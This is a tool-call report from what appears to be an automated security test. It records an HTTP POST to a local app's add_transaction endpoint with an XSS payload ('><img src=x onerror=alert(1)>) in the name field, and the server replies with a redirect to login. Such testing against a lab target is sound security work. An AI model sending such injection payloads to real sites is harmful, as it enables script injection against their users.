# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-5
- **Identifier**: xss_img_onerror_payload
- **Call ID**: 3KuqTLSeYhBUVwKcYumET2o1eyK

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYe3A.a9JRXFGn7tOTwSdi0O5wJK1_Q2E'
https: auto
method: POST
post-params: name="><img src=x onerror=alert(1)>&email=xss2@test.com&amount=2
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/add_transaction
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_transaction)
[info] request packet (564 bytes):
POST /add_transaction HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=.eJwlzrkNwzAMAMBdVKcgZfGxlzEoPnBaO66C7J4AuQnu3fY68zra9jrvfLT9GW1rHB3QVhcOUJtAUoUk6BG6MjL1ZTCMLuCT2As7FmqQZRANAZurkgYvXS2h1F1GWI3RTVTFpcB6OlcSIoA6YubUBV210qn9IveV53-D7fMFgckvCg.atYe3A.a9JRXFGn7tOTwSdi0O5wJK1_Q2E
Content-Type: application/x-www-form-urlencoded
Content-Length: 82

name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&email=xss2%40test.com&amount=2
[info] remote 127.0.0.1:5003 is open
[info] dns: 537ns, connect: 579.221µs, server: 4.364053ms, total: 15.89852ms
[info] response: HTTP/1.1 302 FOUND (body size: 247)
[info] response packet [size:649] saved to /home/djx/yakit-projects/temp/http-response-1595624874.txt
[info] response packet (649 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.6 Python/3.8.17
Date: Tue, 15 Dec 2026 13:50:07 GMT
Content-Type: text/html; charset=utf-8
Location: /login?next=%2Fadd_transaction
Vary: Cookie
Set-Cookie: session=eyJfZmxhc2hlcyI6W3siIHQiOlsibWVzc2FnZSIsIlBsZWFzZSBsb2cgaW4gdG8gYWNjZXNzIHRoaXMgcGFnZS4iXX1dfQ.atYgDw.tY2HshZwEQA0yQvr3W5VVNE0cGk; HttpOnly; Path=/
Connection: close
Content-Length: 247

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/login?next=%2Fadd_transaction">/login?next=%2Fadd_transaction</a>. If not, click the link.

``````````

## STDERR

(empty)
